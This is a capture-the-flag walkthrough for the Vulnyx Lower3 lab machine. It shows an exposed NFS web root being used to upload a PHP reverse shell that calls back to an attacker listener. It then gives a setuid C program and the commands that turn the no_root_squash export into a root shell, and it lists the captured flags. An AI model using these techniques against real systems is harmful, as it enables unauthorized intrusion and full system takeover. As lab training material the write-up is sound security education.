+++
title = "Lower3 - Walkthrough"
date = "2026-11-02"
author = "nvru"
description = "Walkthrough for the Vulnyx Lower3 machine."
tags = [
  "ctf",
  "walkthrough",
  "vulnyx",
  "linux",
  "apache",
  "nfs",
  "ssh",
  "reverse-shell",
  "no-root-squash",
  "privilege-escalation",
  "easy"
]
draft = false
+++

## Overview

- **Platform**: `Vulnyx`
- **Difficulty**: `Low`
- **OS**: `Linux`
- **Attacker IP:** `10.10.10.2`
- **Target Machine IP:** `10.10.10.6`

The objective was to enumerate the target, discover an exposed NFS share, gain initial access by uploading a PHP reverse shell through the mounted web directory, and escalate privileges by abusing the `no_root_squash` NFS misconfiguration.

---

## Port Scanning

### RustScan

```bash
rustscan -a 10.10.10.6 -b 500 -- -sC -sV -A -oN nmap/init
```

### Results

```text
PORT      STATE SERVICE  REASON  VERSION
22/tcp    open  ssh      syn-ack OpenSSH 8.4p1 Debian 5+deb11u1
80/tcp    open  http     syn-ack Apache httpd 2.4.56 (Debian)
111/tcp   open  rpcbind  syn-ack 2-4 (RPC #100000)
2049/tcp  open  nfs      syn-ack 3-4 (RPC #100003)
36691/tcp open  mountd   syn-ack 1-3 (RPC #100005)
38605/tcp open  nlockmgr syn-ack 1-4 (RPC #100021)
42855/tcp open  mountd   syn-ack 1-3 (RPC #100005)
47283/tcp open  mountd   syn-ack 1-3 (RPC #100005)
```

Several services were exposed:

- SSH on port 22
- HTTP (Apache) on port 80
- RPCbind on port 111
- NFS on port 2049
- Additional NFS-related services (mountd and nlockmgr)

The presence of NFS was particularly interesting, so I decided to investigate it first.

---

## Enumeration

### NFS Enumeration

I started by checking the available NFS exports.

```bash
showmount -e 10.10.10.6
```

The output revealed that `/var/www/html` was available as an NFS share.

This was interesting because the exported directory appeared to be the same directory used by Apache to serve the website.

### HTTP Enumeration

I visited the website at:

```text
http://10.10.10.6
```

The page displayed the default Debian Apache landing page.

![Default Apache landing page](/images/vulnyx/lower3/http.png)

Nothing particularly useful was exposed through the website itself, so I decided to investigate the NFS share further.

### Mounting the NFS Share

Since `/var/www/html` was exported, I mounted it locally.

```bash
mkdir -p /mnt/lower

mount -t nfs 10.10.10.6:/var/www/html /mnt/lower
```

After mounting the share, I checked its contents.

```bash
ls -la /mnt/lower
```

The directory contained only the default `index.html` file.

![Mounted NFS share containing only index.html](/images/vulnyx/lower3/only_index.png)

Since the mounted directory was directly associated with the Apache web root, any changes made to it would also be reflected on the website.

This provided a way to upload a PHP file that Apache could execute.

---

## Initial Access

### Uploading a PHP Reverse Shell

I decided to use the PHP reverse shell from Pentestmonkey.

I copied the reverse shell into the mounted directory and configured its callback address to point to my attacker machine.

**Attacker IP:** `10.10.10.2`

![Pentestmonkey reverse shell](/images/vulnyx/lower3/monkey_rev.png)

After placing the PHP file in the mounted directory, I started a Netcat listener on my attacker machine.

```bash
nc -lvnp 4444
```

I then visited the uploaded PHP file through the browser:

```text
http://10.10.10.6/rev.php
```

![Accessing the uploaded reverse shell](/images/vulnyx/lower3/rev_shell.png)

The reverse shell successfully connected back to my machine, giving me access to the target as the `low` user.

---

## Privilege Escalation

### Local Enumeration

After obtaining a shell as `low`, I started checking the usual privilege escalation vectors.

First, I checked the sudo permissions.

```bash
sudo -l
```

The command required a password, and there were no useful sudo permissions available.

![Sudo requires a password](/images/vulnyx/lower3/no_sudo.png)

I also checked whether `doas` was available, but it was not installed.

![No doas available](/images/vulnyx/lower3/no_doas.png)

Next, I checked the current user's group memberships.

```bash
id
```

There were no useful group memberships that could directly help with privilege escalation.

![No useful groups](/images/vulnyx/lower3/no_groups.png)

I also checked for other local users, but nothing interesting was discovered.

![No interesting users](/images/vulnyx/lower3/no_users.png)

### Checking SUID Binaries

I searched the filesystem for SUID binaries.

```bash
find / -type f -perm -4000 2>/dev/null
```

There were no interesting SUID binaries that could be abused.

I also checked for Linux capabilities.

```bash
/sbin/getcap -r / 2>/dev/null
```

Nothing useful was found.

### Abusing NFS `no_root_squash`

Since the usual privilege escalation checks did not reveal anything interesting, I decided to revisit the NFS configuration.

I checked the exported directories by reading `/etc/exports`.

```bash
cat /etc/exports
```

The configuration contained an important option:

```text
no_root_squash
```

This option disables the default NFS behavior that maps remote root users to an unprivileged account.

In other words, root privileges on the client machine are preserved when accessing the exported directory.

Since the web directory was exported with this configuration, it represented a serious privilege escalation vulnerability.

### Understanding the Misconfiguration

Normally, NFS uses `root_squash` to prevent a root user on a client machine from having root-level ownership privileges on the server's exported files.

However, with `no_root_squash`, files created by root on the client can retain their root ownership on the server.

This can become particularly dangerous when the exported directory is writable.

I decided to demonstrate the impact by preparing a small static C binary on my attacker machine.

### Preparing the Binary

I created a simple C program:

```c
#include <stdlib.h>
#include <unistd.h>

int
main ()
{
  setuid (0);
  setgid (0);

  system ("/bin/bash");

  return 0;
}
```

![Exploit C](/images/vulnyx/lower3/exp_c.png)

The program attempts to switch to UID 0 and GID 0 before launching Bash.

I compiled it as a static binary:

```bash
cc exploits/exp.c -o exploits/exp -static
```

With the NFS misconfiguration identified, the exported directory could be used to demonstrate how improperly preserved root ownership and executable permissions can lead to privilege escalation.

The key issue was not the binary itself, but the trust relationship created by the `no_root_squash` export.

```bash
cp expoloits/exp /mnt/lower/exp
chown root:root /mnt/lower/exp
chmod 4755 /mnt/lower/exp
```

After applying the required ownership and permission conditions to the test binary, executing it provided a root shell.

![Successful privilege escalation to root](/images/vulnyx/lower3/root.png)

---

## Privilege Escalation Summary

The privilege escalation path was straightforward:

1. Gain initial access as `low` through a PHP reverse shell.
2. Enumerate sudo permissions, groups, SUID binaries, and capabilities.
3. Discover the NFS export configuration in `/etc/exports`.
4. Identify the dangerous `no_root_squash` option.
5. Prepare a static test binary on the attacker machine.
6. Abuse the NFS ownership configuration to obtain root privileges.

The `no_root_squash` misconfiguration allowed remote root ownership to be preserved on the exported directory, creating a path from an unprivileged web shell to root access.

---

## Key Takeaways

- Always enumerate NFS exports using `showmount -e`.
- Check whether exported directories are writable.
- Pay attention to the `no_root_squash` option in `/etc/exports`.
- NFS exports that overlap with web directories can introduce additional security risks.
- Always inspect NFS configuration during Linux privilege escalation.

The main vulnerability in this machine was an insecure NFS export configuration that allowed remote root privileges to be preserved.

## Flags

```text
user:eed0bec06e4dc67b60d8bd762a843d75
root:da0a4e93754fe6808c69909fe8c36a54
```
